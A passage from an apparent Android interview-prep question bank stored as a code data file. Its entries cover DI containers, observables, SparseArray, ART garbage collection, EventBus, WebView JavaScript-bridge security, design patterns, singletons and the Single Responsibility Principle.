- Multibindings (\`@IntoSet\`/\`@IntoMap\`) map to a hand-rolled container needing the registry's value type to itself be a \`MutableList\`/\`MutableMap\` that multiple \`register\` calls append to, keyed by the target type`,
    answer: `- Frame DI as mechanics, not magic: a registry plus recursive resolution is the whole idea
- A hand-rolled container is fine for a small app or a test harness; its errors just arrive late
- Reach for Dagger/Hilt when the graph is big enough that late cycle/missing-binding failures and manual registration hurt`,
    followUp: `**Follow-up:** Why does a hand-rolled reflection-based DI container tend to be slower at app startup than Dagger?
> Reflection-based resolution (Koin's underlying mechanism before its recent compile-time mode) walks the dependency graph and does constructor lookups via reflection at first-use time — this cost is paid at runtime, often during cold start. Dagger's generated \`Factory\` classes are plain constructor calls the JIT/AOT compiler can inline, so the graph-walking cost is paid once, at compile time, not on every app launch.

**Follow-up:** What would you have to write from scratch, and what does Dagger or Hilt automate for you?`,
    redFlags: `- Thinks DI frameworks are magic rather than mechanical registry + resolution
- Builds the container as a global mutable map that tests share and never reset`,
  },
  {
    id: 'tech-176',
    type: 'technical',
    num: 176,
    difficulty: 'M',
    star: false,
    section: 'Architecture',
    title: 'How would you build a minimal observable from scratch?',
    tags: [ 'architecture', 'internals', 'observer-pattern', 'notion', 'data-binding' ],
    related: [ 'tech-136', 'tech-138' ],
    keyPoints: `- Minimum viable shape: a value holder plus a mutable list of listener callbacks; \`setValue(x)\` stores the value and iterates the listener list invoking each with the new value
- Subscription returns a handle (or the listener reference itself) so a caller can unsubscribe — without this you leak every subscriber for the observable's lifetime, the exact bug LiveData's lifecycle-awareness exists to prevent
- LiveData's actual addition over this minimal version: it wraps the plain observer list with \`LifecycleOwner\` awareness — internally it keeps a \`LifecycleBoundObserver\` wrapper per subscriber that checks \`lifecycle.currentState.isAtLeast(STARTED)\` before dispatching, and auto-removes itself on \`ON_DESTROY\` via a \`LifecycleObserver\` callback, which is why LiveData never needs manual unsubscribe in an Activity/Fragment
- StateFlow's addition: it's a \`SharedFlow\` under the hood with \`replay = 1\` and distinct-until-changed semantics baked in — a "current value" concept a bare Observer pattern doesn't have unless you add it (store \`lastValue\`, immediately invoke a new subscriber with it)
- Thread-safety a real implementation needs that a toy one skips: the listener list itself needs to be a \`CopyOnWriteArrayList\` or synchronized structure, since \`setValue\` iterating it while another thread concurrently subscribes/unsubscribes is a \`ConcurrentModificationException\` waiting to happen`,
    answer: `- Explain reactive holders as "a stored value plus a callback list" — everything else is policy on top
- Name the policies that matter in production: lifecycle gating, main-thread dispatch, equality de-duplication, thread safety
- Use that model to predict behaviour (missed events, duplicate emissions) instead of memorising API rules`,
    followUp: `**Follow-up:** Why does LiveData enforce main-thread-only \`setValue()\`, while \`postValue()\` exists as an escape hatch?
> LiveData dispatches to observers synchronously on whatever thread called \`setValue()\` — since observers are typically UI code, that must be the main thread. \`postValue()\` exists for background threads: it posts the value update to the main thread via a Handler rather than dispatching immediately, and multiple rapid \`postValue()\` calls before the main thread catches up coalesce to just the last value.

**Follow-up:** What are LiveData and StateFlow actually doing underneath, as a data-binding primitive?

**Asked as: How would you implement a minimal Observable/data-binding primitive from scratch — what LiveData and StateFlow are actually doing underneath?**`,
    redFlags: `- Describes LiveData/StateFlow only by their public API, with no model of what's happening inside \`setValue\`
- Implements the listener list with a plain \`ArrayList\` and hits \`ConcurrentModificationException\` when a listener unsubscribes during dispatch`,
  },
  {
    id: 'tech-177',
    type: 'technical',
    num: 177,
    difficulty: 'M',
    star: false,
    section: 'Performance & Security',
    title: '`SparseArray` vs `HashMap`: when does `SparseArray` win?',
    tags: [ 'performance', 'collections', 'memory', 'notion' ],
    related: [ 'tech-119', 'ds-10' ],
    keyPoints: `- \`HashMap<Integer, V>\` autoboxes every \`int\` key to an \`Integer\` object — each key is a separate heap allocation, plus hash-bucket overhead (array of buckets, linked/tree nodes for collisions)
- \`SparseArray<V>\` stores keys as a raw \`int[]\` array (no boxing) and values as a parallel \`Object[]\` array, kept sorted by key — lookup is binary search, O(log n), not the HashMap's average O(1)
- The actual tradeoff: SparseArray wins on memory (no boxed Integer objects, no bucket/node overhead) but loses on lookup speed at scale — Android's own documentation says the memory win only clearly beats the O(1)-vs-O(log n) tradeoff below roughly a few thousand entries
- Insertion/removal on SparseArray is O(n) (array shift), not O(1) like HashMap's bucket insert — a SparseArray used as a frequently-mutated large collection can be *slower* than a HashMap despite using less memory
- Where it genuinely wins: small-to-medium collections keyed by primitive \`int\` that live for a while (e.g. a \`ViewHolder\` type-to-count map, tracking sparse indices in a \`RecyclerView\`), especially in memory-constrained contexts where GC pressure from boxed Integers matters more than raw throughput
- \`LongSparseArray\` and \`SparseBooleanArray\`/\`SparseIntArray\` exist for the same reason — avoid boxing \`Long\`/\`Boolean\`/\`Integer\` values too, not just keys`,
    answer: `- \`SparseArray\` trades HashMap's O(1) average lookup for O(log n) binary search, in exchange for avoiding \`Integer\` autoboxing and bucket/node overhead
- It wins on memory for small-to-medium int-keyed collections; it loses on both lookup (log n vs O(1)) and insertion (O(n) array shift vs O(1) bucket insert) at scale
- Right call for a few hundred-to-low-thousands entries under memory pressure; wrong call as a default replacement for HashMap in a hot, large, or insert-heavy path`,
    followUp: `**Follow-up:** Would you reach for SparseArray in a hot path processing tens of thousands of entries per frame?
> No — the O(log n) binary-search lookup and O(n) insertion cost lose to HashMap's O(1) average case at that scale, even accounting for boxing overhead. SparseArray is a small/medium-collection memory optimization, not a general HashMap replacement; using it as a default "because it's Android-native" without measuring is the premature-optimization trap.

**Follow-up:** When is choosing \`SparseArray\` a premature micro-optimization?

**Asked as: \`SparseArray\` vs \`HashMap<Integer, V>\` — when does the Android-specific collection actually win, and when is it a premature micro-optimization?**`,
    redFlags: `- Recommends \`SparseArray\` universally "because it's more efficient" without naming the actual tradeoff (memory vs lookup speed)`,
  },
  {
    id: 'tech-178',
    type: 'technical',
    num: 178,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'How does Android\'s memory model and garbage collection work?',
    tags: [ 'memory', 'gc', 'art', 'internals', 'notion' ],
    related: [ 'tech-119' ],
    keyPoints: `- Stack: one per thread, holds primitive local variables and object *references* (not the objects themselves) plus the call frame (return address, method parameters) — freed automatically when a method returns, no GC involvement, extremely cheap
- Heap: shared across all threads, holds every object instance (including boxed primitives) — this is what the garbage collector manages, and it's the thing that fills up and triggers GC pauses or OOM
- ART's generational hypothesis: most objects die young (a short-lived lambda, a temporary list) — so ART splits the heap into a young generation (where new allocations land) and an old/tenured generation (objects that survived several young-gen collections)
- Young-gen collection is fast and frequent: since most objects there are already garbage, a copying collector can just find the few survivors and move them, rather than scanning the whole heap
- Old-gen collection is a full concurrent mark-sweep pass — much more expensive, but happens far less often because surviving objects tend to actually stay alive (a \`Singleton\`, an \`Application\`-scoped cache)
- ART (since Android 5.0) replaced Dalvik's JIT-only model with AOT compilation at install time (\`dex2oat\`) plus a JIT for further-optimizing hot paths at runtime — this is orthogonal to the memory model but frequently confused with it: AOT/JIT affects *execution speed*, generational GC affects *memory reclamation*
- Since Android 8.0 (Oreo), Bitmap pixel data moved off the Java heap into native memory — this is why large bitmaps used to cause \`OutOfMemoryError\` even with heap headroom, and why native-heap leaks (not visible in a plain Java heap dump) are a distinct failure mode from tech-119's Java-object leak causes`,
    answer: `- Keep allocation churn off hot paths (draw, bind, scroll) — young-gen GC is cheap, but not free on a 16ms budget
- Treat long-lived caches as old-gen citizens: size them deliberately and clear them on memory pressure
- For bitmap-heavy OOMs, profile native memory as well as the Java heap`,
    followUp: `**Follow-up:** Why can an app OOM even when \`Runtime.getRuntime().freeMemory()\` shows headroom?
> \`freeMemory()\` reports free space within the current Java heap allocation, not the hard per-app heap ceiling (\`getMemoryClass()\`) nor native heap usage. A large native allocation (bitmap pixel data since Oreo, or a native library leak) can exhaust the process's actual memory budget while the Java heap itself still looks fine — this is exactly why bitmap-heavy OOMs need the native heap profiler, not just a Java heap dump.

**Asked as: Walk through Android's memory model: what lives on the stack vs the heap, and how does ART's generational GC actually work?**`,
    redFlags: `- Conflates "stack vs heap" with "AOT vs JIT" — they answer different questions (memory location vs execution strategy)
- Allocates objects inside \`onDraw\` or \`onBindViewHolder\` and blames "the GC" for jank
- Diagnoses bitmap OOMs purely from a Java heap dump`,
  },
  {
    id: 'tech-179',
    type: 'technical',
    num: 179,
    difficulty: 'M',
    star: false,
    section: 'Architecture',
    title: 'Why has EventBus fallen out of favor?',
    tags: [ 'architecture', 'eventbus', 'notion' ],
    related: [ 'tech-136', 'tech-17' ],
    keyPoints: `- Core idea: a global singleton bus — components \`register()\` to receive events and \`post(event)\` to broadcast one, completely decoupling the publisher from any knowledge of who's listening (unlike a direct callback/interface reference)
- greenrobot's \`EventBus\` (the library most commonly meant by the name) used reflection or annotation-processed \`@Subscribe\` methods to route posted events to the right handlers by event type, with configurable thread delivery (\`POSTING\`, \`MAIN\`, \`BACKGROUND\`, \`ASYNC\`)
- Why it fell out of favor: the same total decoupling that makes it convenient makes the app's data flow untraceable — "who's listening for this event, and in what order" isn't discoverable from reading the posting site, unlike a typed \`SharedFlow<Event>\` where consumers are visible from the type's usages
- Structured-concurrency conflict: EventBus's global bus has no relationship to Android lifecycles or coroutine scopes — the library needs its own manual \`register()\`/\`unregister()\` lifecycle calls (classic leak source if forgotten), whereas a \`SharedFlow\` collected inside \`lifecycleScope\`/\`viewModelScope\` is automatically cancelled when its scope ends
- The modern replacement isn't "nothing," it's \`SharedFlow\`/\`Channel\` for the same pub/sub need — same decoupling, but type-safe (compile-time-checked event types vs reflection-based dispatch), lifecycle-integrated via structured concurrency, and testable without a real bus singleton
- Legitimate remaining use case: cross-cutting concerns spanning many unrelated modules where wiring an explicit \`SharedFlow\` dependency into every consumer would be more coupling than the decoupled bus — but even then, most codebases prefer an explicit shared repository/use-case over a bus today`,
    answer: `- Don't introduce a global event bus in new code
- For one-off events use a scoped \`SharedFlow\`/\`Channel\`; for state use \`StateFlow\` — both have an owner you can find
- When migrating legacy EventBus code, replace one event type at a time behind a small interface`,
    followUp: `**Follow-up:** What's the specific leak EventBus caused that \`SharedFlow\` collected in \`lifecycleScope\` avoids by construction?
> A \`Fragment\`/\`Activity\` calling \`EventBus.getDefault().register(this)\` in \`onStart()\` but never \`unregister()\` in the matching \`onStop()\` (or crashing before reaching it) keeps that Fragment/Activity referenced by the bus's internal subscriber map for the app's lifetime — a classic static-reference leak. \`lifecycleScope.launch { flow.collect { ... } }\` ties collection to the lifecycle automatically; when the scope is cancelled, the collector — and any reference it held — is released with it, no manual unregister step to forget.

**Follow-up:** Why has the pattern largely fallen out of favor, and what replaces it in Kotlin codebases?`,
    redFlags: `- Recommends EventBus for new code without acknowledging the SharedFlow/Channel alternative
- Registers in \`onStart\` and unregisters in \`onDestroy\` — mismatched callbacks that deliver events to a stopped screen
- Can't articulate why "totally decoupled" data flow is a debugging liability, not purely a feature`,
  },
  {
    id: 'tech-180',
    type: 'technical',
    num: 180,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'What security risks does `WebView` introduce?',
    tags: [ 'webview', 'security', 'notion' ],
    related: [ 'tech-164', 'tech-171' ],
    keyPoints: `- \`addJavascriptInterface(obj, name)\` exposes a Kotlin/Java object's \`@JavascriptInterface\`-annotated methods directly to any JavaScript running inside the WebView — if that WebView ever loads untrusted or attacker-influenced content, the attacker's JS can call your native code
- The historical CVE class (pre-API 17, and any un-annotated exposure even after): before \`@JavascriptInterface\` annotation enforcement was added in API 17 (Android 4.2), *every* public method on the bridged object was callable from JS via Java reflection — including things like \`Runtime.exec()\` reachability through reflection gadgets, letting a malicious page achieve arbitrary code execution
- Mitigations beyond the annotation: only load trusted, first-party content in any WebView with a JS bridge attached; validate/whitelist the origin before \`loadUrl()\` if the URL is ever attacker-influenced (deep link, intent extra); never bridge a method that performs a sensitive action (file access, payment, credential read) without additional per-call validation on the native side, since the bridge itself has no origin-checking built in
- \`setJavaScriptEnabled(true)\` is required for the bridge to work at all — if a WebView doesn't need to run JS (e.g. rendering static trusted HTML), leaving it disabled removes this entire attack surface by default
- Mixed content and cleartext traffic: a WebView loading \`https://\` content that pulls a sub-resource over \`http://\` (mixed content) or any WebView allowed to load \`http://\` URLs at all (governed by \`usesCleartextTraffic\` in the network security config) both weaken the origin/integrity guarantees the JS bridge risk analysis assumes
- File-access risk: \`setAllowFileAccess\`/\`setAllowFileAccessFromFileURLs\` defaults have tightened across API levels specifically because a WebView with file-URL access plus a JS bridge could let malicious JS read arbitrary app-private files — disable both unless the WebView specifically needs to render local files`,
    answer: `- \`addJavascriptInterface\` exposes native methods to any JS the WebView runs — dangerous the moment the WebView can load untrusted or attacker-influenced content
- Pre-API-17, ALL public methods were reflectively callable from JS (CVE-class arbitrary code execution); \`@JavascriptInterface\` annotation scoping is mandatory now, but doesn't replace origin validation
- Mitigate with: origin allowlisting before \`loadUrl()\`, disabling JS/file-access unless actually needed, never bridging sensitive native actions without per-call validation on the native side`,
    followUp: `**Follow-up:** Your app loads a WebView pointed at a URL that came from a deep link. What's the actual attack path if you've also called \`addJavascriptInterface\`?
> A malicious app sends a deep link with a URL pointing to an attacker-controlled page instead of your trusted domain. If that URL isn't validated against an allowlist before \`loadUrl()\`, the WebView renders the attacker's page — which now has direct JS access to whatever native methods you bridged via \`addJavascriptInterface\`, turning a URL-spoofing issue into native code execution. The fix is validating the URL's origin before load, not just trusting whatever the deep link contained.`,
    redFlags: `- Uses \`addJavascriptInterface\` without mentioning the \`@JavascriptInterface\` annotation requirement or origin validation
- Keeps \`minSdk\` below 17 support paths with a JS bridge enabled, re-opening the reflection-based exposure
- Enables JS/file access on a WebView "just in case" without scoping it to what the WebView actually needs to render`,
  },
  {
    id: 'tech-181',
    type: 'technical',
    num: 181,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Where does the Builder pattern appear in Android?',
    tags: [ 'design-patterns', 'creational', 'android-sdk', 'palo-alto' ],
    related: [ 'tech-182', 'tech-183', 'tech-184' ],
    keyPoints: `- **Android SDK Builders you use daily:** \`AlertDialog.Builder\`, \`NotificationCompat.Builder\`, \`Retrofit.Builder\`, \`RoomDatabase.Builder\`, \`OkHttpClient.Builder\`, \`WorkRequest.Builder\` — all share the same fluent API shape: optional setters return \`this\`, required params go in the constructor or a \`build()\` method
- **Why Android uses it:** construction with many optional configs (priority, channel, timeout, retry policy, interceptors) without telescoping constructors; validation happens in \`build()\` so invalid combos fail fast
- **Writing your own:** use when your class has 4+ optional parameters, or when construction logic is complex (e.g. a \`UserProfile.Builder\` that computes derived fields, validates email format, sets defaults). Kotlin’s \`apply {}\` and default args reduce the need, but Builder still wins for:
  - Immutable result (all fields \`val\`)
  - Validation that depends on multiple fields together
  - Multiple representation targets (e.g. same builder produces JSON, ProtoBuf, and Room entity)
- **Kotlin-specific alternatives:** data class with default args + \`copy()\`, or a DSL with \`apply {}\` — prefer these for simple cases; Builder remains the right tool when the construction process itself has logic
- **Thread-safety note:** the Builder instance itself is NOT thread-safe; confine to one thread or synchronize. The built object can be immutable and thus thread-safe`,
    answer: `- In Kotlin, start with named and default arguments; reach for a Builder only when construction needs validation or staged steps
- Keep the built object immutable and validate everything in \`build()\`
- Recognise SDK Builders as the reason those APIs stay source-compatible as options grow`,
    followUp: `**Follow-up:** Why doesn’t \`AlertDialog\` just use a constructor with default arguments instead of a Builder?
> Because \`AlertDialog\` has ~15 optional configuration knobs (title, message, icon, buttons, list items, custom view, cancelable, onDismissListener, etc.). A constructor with 15 default args is unreadable at the call site — \`new AlertDialog(ctx, null, null, "Hi", null, null, true, ...)\` — and you can’t validate combinations (e.g. single-choice list + custom view is invalid). Builder groups related config, validates in \`build()\`, and reads fluently.

**Follow-up:** Which Android SDK classes show the Builder pattern, and when would you write your own?`,
    redFlags: `- Thinks Builder is "just for Java" — Kotlin codebases still use it for complex construction (Retrofit, Room, OkHttp are Kotlin-first)
- Creates a Builder for a class with 2-3 parameters — just use default args
- Makes Builder methods not return \`this\`, breaking fluent chaining
- Doesn’t validate in \`build()\`, letting invalid object states slip through`,
  },
  {
    id: 'tech-182',
    type: 'technical',
    num: 182,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Where does the Factory pattern appear in Android?',
    tags: [ 'design-patterns', 'creational', 'android-sdk', 'viewmodel', 'palo-alto' ],
    related: [ 'tech-181', 'tech-183', 'tech-25' ],
    keyPoints: `- **Android SDK factories you interact with:** \`Fragment.instantiate()\` (legacy), \`FragmentFactory\` (since API 28), \`ViewModelProvider.Factory\`, \`RecyclerView.Adapter\` (creates \`ViewHolder\`s), \`ContentProvider\` (creates \`Cursor\`s), \`PagerAdapter\` (creates pages)
- **\`ViewModelProvider.Factory\` vs simple factory function:** a factory function \`() -> ViewModel\` works for parameterless VMs. \`Factory\` exists because ViewModels often need constructor args (\`SavedStateHandle\`, repository, use case) — \`Factory.create(modelClass, extras)\` receives the \`CreationExtras\` (which includes \`SavedStateHandle\`) so Hilt/Koin can inject dependencies *and* the framework can pass framework-provided args
- **The \`CreationExtras\` contract:** since Activity 1.5.0/Fragment 1.5.0, \`ViewModelProvider.Factory.create(Class<T>, CreationExtras)\` is the only method. \`CreationExtras\` is a key-value store containing \`SavedStateHandle\`, \`ViewModelStore\`, \`defaultArgs\` — this is how a single factory interface supports both manual injection and DI frameworks without knowing about each other
- **Abstract Factory in Android:** \`ViewModelProvider.Factory\` is effectively an Abstract Factory — it produces a family of related objects (any \`ViewModel\` subtype) without the caller knowing the concrete classes. Hilt’s generated \`ViewModelFactory\` implements this interface
- **When to write a custom Factory:** you have a ViewModel with non-DI constructor args (e.g. a \`userId\` passed from a previous screen) that can’t come from Hilt. Your factory pulls the DI deps from Hilt *and* adds the runtime arg: \`MyViewModelFactory @Inject constructor(private val repo: UserRepository) : ViewModelProvider.Factory { override fun create(modelClass, extras) = MyViewModel(repo, extras[USER_ID_KEY]!!) }\``,
    answer: `- Use Hilt's \`@HiltViewModel\` by default; write a custom factory only for runtime arguments DI can't know
- When you do, build on \`CreationExtras\` (or assisted injection) so \`SavedStateHandle\` keeps working
- Use \`FragmentFactory\` whenever a Fragment needs constructor dependencies`,
    followUp: `**Follow-up:** Why can’t Hilt just inject the \`userId\` directly into the ViewModel constructor?
> Because \`userId\` is a runtime value from a navigation argument or intent extra — it doesn’t exist at the composition root where Hilt builds the object graph. The Factory pattern lets you split: Hilt provides the long-lived dependencies (repositories, use cases) at graph-creation time, and the Factory adds the short-lived runtime args at ViewModel-creation time.

**Follow-up:** How does \`ViewModelProvider.Factory\` differ from a simple factory function?`,
    redFlags: `- Implements \`ViewModelProvider.Factory\` but ignores \`CreationExtras\`, breaking SavedStateHandle and defaultArgs
- Uses a factory function \`() -> MyViewModel\` for a VM that needs \`SavedStateHandle\` — crashes on process death/recreation
- Passes Fragment constructor arguments directly instead of through \`FragmentFactory\` or arguments, crashing on recreation`,
  },
  {
    id: 'tech-183',
    type: 'technical',
    num: 183,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Where does the Decorator pattern appear in Android?',
    tags: [ 'design-patterns', 'structural', 'android-sdk', 'palo-alto' ],
    related: [ 'tech-182', 'tech-184', 'tech-185' ],
    keyPoints: `- **\`ContextWrapper\` (the classic Decorator):** wraps a base \`Context\` and delegates all calls to it, allowing you to override specific behaviors (\`getResources()\`, \`getTheme()\`, \`getPackageName()\`) without subclassing \`ContextImpl\`. Used by \`ContextThemeWrapper\` (theming), \`Activity\` (adds window/token), \`Service\`, \`Application\` — every Android component is a decorated Context
- **Java/Kotlin streams:** \`BufferedInputStream\`, \`GZIPInputStream\`, \`CipherInputStream\`, \`DataInputStream\` all wrap an \`InputStream\` and add behavior (buffering, compression, encryption, typed reads) — this is the textbook Decorator pattern, and Android uses it heavily for network/disk I/O
- **\`RecyclerView.ItemDecoration\`:** NOT a classic Decorator (doesn’t wrap the Adapter), but applies the same principle — adds visual offsets, dividers, or drawing *around* items without modifying the Adapter or ViewHolder. Multiple decorations stack: \`rv.addItemDecoration(divider); rv.addItemDecoration(gridSpacing)\` — each draws independently
- **\`TextView\` spans:** \`ForegroundColorSpan\`, \`BackgroundColorSpan\`, \`ClickableSpan\`, \`UnderlineSpan\` decorate a \`Spannable\` with rendering behavior — multiple spans compose on the same text
- **When to use vs inheritance:** Decorator wins when you need to combine behaviors dynamically at runtime (e.g. a stream that’s *both* buffered *and* compressed). Inheritance locks you into a single combination at compile time
- **Android anti-pattern:** wrapping \`Context\` just to access a single system service — prefer \`context.getSystemService()\` directly; \`ContextWrapper\` adds memory overhead and can leak if held too long`,
    answer: `- Reach for a decorator when behaviours must stack independently at runtime
- Prefer composition (wrapping) over a subclass per combination
- Recognise the framework's own decorators so you extend them instead of fighting them`,
    followUp: `**Follow-up:** Why does \`ContextWrapper\` exist if it can leak and adds overhead — why not just subclass \`Context\`?
> Because \`Context\` is an abstract class whose concrete implementation (\`ContextImpl\`) is internal to the framework. You *cannot* subclass \`ContextImpl\` — it’s package-private. \`ContextWrapper\` is the framework’s sanctioned extension point: it delegates to the real ContextImpl while letting you override only what you need. The leak risk is real — never hold a ContextWrapper longer than its wrapped Context’s lifecycle.`,
    redFlags: `- Thinks \`ContextWrapper\` is just for theming — it’s how every Activity/Service/Application gets its Context behavior
- Uses \`ContextWrapper\` to access a single system service — \`context.getSystemService()\` is simpler and leak-free
- Confuses \`ItemDecoration\` with a classic Decorator — it doesn’t wrap the Adapter, it draws *around* items via a callback`,
  },
  {
    id: 'tech-184',
    type: 'technical',
    num: 184,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Where does the Adapter pattern appear in Android?',
    tags: [ 'design-patterns', 'structural', 'android-sdk', 'recyclerview' ],
    related: [ 'tech-183', 'tech-185', 'tech-8' ],
    keyPoints: `- **\`RecyclerView.Adapter\` IS the Adapter pattern:** it adapts a data source (List, Cursor, Flow, PagingSource) to the \`RecyclerView\`’s ViewHolder protocol (\`onCreateViewHolder\`, \`onBindViewHolder\`, \`getItemCount\`). The RecyclerView doesn’t know about your data model — it only knows \`ViewHolder\` and positions
- **\`ListAdapter\` (and \`AsyncListDiffer\`):** adapts a \`List<T>\` to \`RecyclerView.Adapter\` with built-in diffing via \`DiffUtil.ItemCallback\`. You provide the diffing logic; it handles animations and dispatch. This is an Adapter *around* your List data
- **\`ArrayAdapter\` / \`CursorAdapter\` / \`SimpleCursorAdapter\` (legacy):** adapt \`Array\` or \`Cursor\` to \`ListView\`’s \`Adapter\` interface. \`CursorAdapter\` is a two-way adapter: it maps Cursor columns → View fields (\`bindView\`) AND handles \`Cursor\` lifecycle (\`changeCursor\`, \`swapCursor\`)
- **\`PagerAdapter\` / \`FragmentStateAdapter\`:** adapt a collection of Views/Fragments to a pager — \`PagerAdapter\` for the legacy \`ViewPager\`, \`FragmentStateAdapter\` (itself a \`RecyclerView.Adapter\`) for \`ViewPager2\` — different contracts, not interchangeable
- **Your custom Adapters:** when you write \`class MyAdapter(list: List<Item>) : RecyclerView.Adapter<MyVH>() { ... }\`, YOU are implementing the Adapter pattern — adapting your domain model to the RecyclerView’s rendering contract
- **Object vs Class Adapter:** Android almost exclusively uses *Object Adapter* (composition — your Adapter *has a* data source). Class Adapter (inheritance) would mean \`class MyAdapter extends MyDataSource\` — never done in Android because data sources (List, Cursor, Flow) are final or not meant to be extended
- **Common mistake:** putting business logic (filtering, sorting, network calls) inside the Adapter. Adapter’s job is *presentation mapping only* — data transformation belongs in ViewModel/Repository`,
    answer: `- Default to \`ListAdapter\` for list data; drop to a raw \`RecyclerView.Adapter\` only for non-List sources or custom animation control
- Keep adapters dumb: map data to views, nothing more
- Do filtering, sorting and fetching upstream in the ViewModel or repository`,
    followUp: `**Follow-up:** \`ListAdapter\` already uses \`DiffUtil\` — why would you ever need a custom \`RecyclerView.Adapter\` instead of just \`ListAdapter\`?
> \`ListAdapter\` assumes a single \`List<T>\` data source. If your data comes from a \`Cursor\`, a \`PagingSource\`, multiple merged lists, or a custom data structure that isn’t a List, \`ListAdapter\` doesn’t fit. Also, \`ListAdapter\` forces you into its diffing model — if you need fine-grained control over animations (e.g. predictive animations for drag-and-drop), a raw \`RecyclerView.Adapter\` with manual \`notifyItemRangeChanged\` gives you that control.`,
    redFlags: `- Puts filtering/sorting/network calls inside \`onBindViewHolder\` — Adapter is a View mapper, not a data processor
- Reimplements diffing by hand with \`notifyItemChanged\` bookkeeping when \`ListAdapter\` would do it
- Uses \`ArrayAdapter\` or \`CursorAdapter\` in new code — they target legacy \`ListView\``,
  },
  {
    id: 'tech-185',
    type: 'technical',
    num: 185,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Why is DI preferred over hand-rolled Singletons in Android?',
    tags: [ 'design-patterns', 'creational', 'android-sdk', 'di', 'palo-alto', 'thread-safety' ],
    related: [ 'tech-184', 'tech-186', 'tech-175', 'tech-99', 'ds-47' ],
    keyPoints: `- **Framework Singletons you use daily:** \`Application\` subclass (process-global), \`ProcessLifecycleOwner.get()\`, \`WorkManager.getInstance(context)\`, \`MediaController.getInstance()\`, \`FirebaseAnalytics.getInstance()\`, \`Crashlytics.getInstance()\` — these are *true* Singletons enforced by the framework/process lifecycle
- **Why DI replaces hand-rolled Singletons:** a \`@Singleton\` in Hilt/Koin is scoped to a component (Application, Activity, Fragment) — not truly global. This gives you:
  - Testability: swap implementations in tests via a test module
  - Lifecycle alignment: Activity-scoped singletons die with the Activity
  - No static state leakage across tests
- **When you still see a hand-rolled Singleton:** database instances (\`Room.databaseBuilder().build()\` creates a *new* instance on every call, so apps wrap it in a singleton), \`OkHttpClient\` (expensive to create), \`Retrofit\` instance, \`Gson\` — these are *expensive-to-create* objects that are effectively singletons but should still be provided via DI, not a static \`getInstance()\`
- **Kotlin \`object\` declaration:** compiles to a singleton with lazy thread-safe initialization (via \`INSTANCE\` field + static initializer). Fine for stateless utilities (\`object JsonUtils\`), dangerous for stateful things — tests can’t reset it
- **Writing one by hand (Java interviews ask this):** the naive \`if (instance == null) instance = new X()\` is not thread-safe: two threads can both see null and build two instances. Safe options: (1) initialization-on-demand holder, a private static nested class holding \`static final X INSTANCE\` (class loading is lazy and thread-safe, no \`synchronized\`); (2) double-checked locking, which only works when the field is \`volatile\` (see ds-47: otherwise another thread can see a half-constructed object); (3) an eager \`static final\` field or a single-element \`enum\`. Always make the constructor private. Kotlin's \`object\` gives the holder guarantees, and \`by lazy\` defaults to \`SYNCHRONIZED\`
- **Android-specific Singleton pitfalls:**
  - A singleton that needs a \`Context\` may hold only the application context (why: tech-99)
  - Process death: a Singleton in memory doesn’t survive process kill; persisted state needs \`DataStore\`/\`SharedPreferences\`/\`Room\`
  - Multi-process apps: a Singleton in one process is NOT shared with other processes (each process has its own heap)
- **The real rule:** if it holds state or has a lifecycle, it belongs in DI. If it’s a stateless utility, \`object\` is fine. Never write \`static getInstance()\` in Android code`,
    answer: `- Stateful or lifecycle-bound → provide it through DI as a scoped binding; stateless utility → a Kotlin \`object\` is fine
- Expensive shared objects (OkHttpClient, Retrofit, the Room DB) are still one-per-process — DI just owns that decision
- Never hand-write a \`static getInstance()\`: it hides the dependency and can't be swapped in tests`,
    followUp: `**Follow-up:** What actually goes wrong if two parts of the app each call \`Room.databaseBuilder(...).build()\` for the same file?
> You get two \`RoomDatabase\` instances with separate connection pools and separate invalidation trackers: a write through one does not notify \`Flow\`/\`LiveData\` queries observing the other, so the UI goes stale, and concurrent writers can hit \`SQLITE_BUSY\`. That is why the database is provided once, as a \`@Singleton\` binding in \`SingletonComponent\` — the DI graph, not a static field, guarantees one instance.

**Follow-up:** Write a thread-safe singleton in Java.
> Private constructor plus the holder idiom: \`private static class Holder { static final Foo INSTANCE = new Foo(); } public static Foo getInstance() { return Holder.INSTANCE; }\`. The JVM initialises \`Holder\` lazily on first use and under a class-loading lock, so it is lazy and thread-safe with no \`synchronized\`. Double-checked locking also works, but only with a \`volatile\` field. In Kotlin, write \`object Foo\`.

**Follow-up:** Where do Singletons appear in Android, and what are the risks of rolling your own?`,
    redFlags: `- Writes \`class MySingleton { companion object { @Volatile private var INSTANCE: MySingleton? = null; fun getInstance() = INSTANCE ?: synchronized(this) { INSTANCE ?: MySingleton().also { INSTANCE = it } } } }\` in 2024 — just use \`object\` or DI
- Keeps mutable state in a Kotlin \`object\` and then fights flaky tests that leak state into each other
- Expects a singleton to be shared across the app's \`:remote\` processes
- Answers the Java question with a bare null-check \`getInstance()\` and no synchronisation, or with double-checked locking on a non-\`volatile\` field`,
  },
  {
    id: 'tech-186',
    type: 'technical',
    num: 186,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'How does the Single Responsibility Principle apply in Android?',
    tags: [ 'solid-principles', 'architecture', 'viewmodel', 'god-viewmodel' ],
    related: [ 'tech-187', 'tech-188' ],
    keyPoints: `- **The Android SRP violation:** a \`UserProfileViewModel\` that:
  1. Calls \`Retrofit\` to fetch user data (networking)
  2. Maps DTO → domain model (mapping)
  3. Saves to \`Room\` (persistence)
  4. Handles \`Navigation\` to edit screen (navigation)
  5. Shows \`Snackbar\` on error (UI side-effects)
  This class has 5 reasons to change: API changes, schema changes, DB changes, nav graph changes, UX changes
- **Proper split (each has ONE reason to change):**
  - \`UserRepository\` interface + \`UserRepositoryImpl\` — networking + caching + DTO mapping (data source changes)
  - \`UserMapper\` — DTO → domain model conversion (model changes)
  - \`GetUserUseCase\` — orchestrates repo + mapper, applies business rules (business logic changes)
  - \`ProfileNavigator\` interface + impl — navigation actions (nav graph changes)
  - \`UserProfileViewModel\` — holds UI state (\`StateFlow<UserProfileUiState>\`), delegates to UseCase, calls Navigator (UI/state changes)
- **Why this matters in Android:**
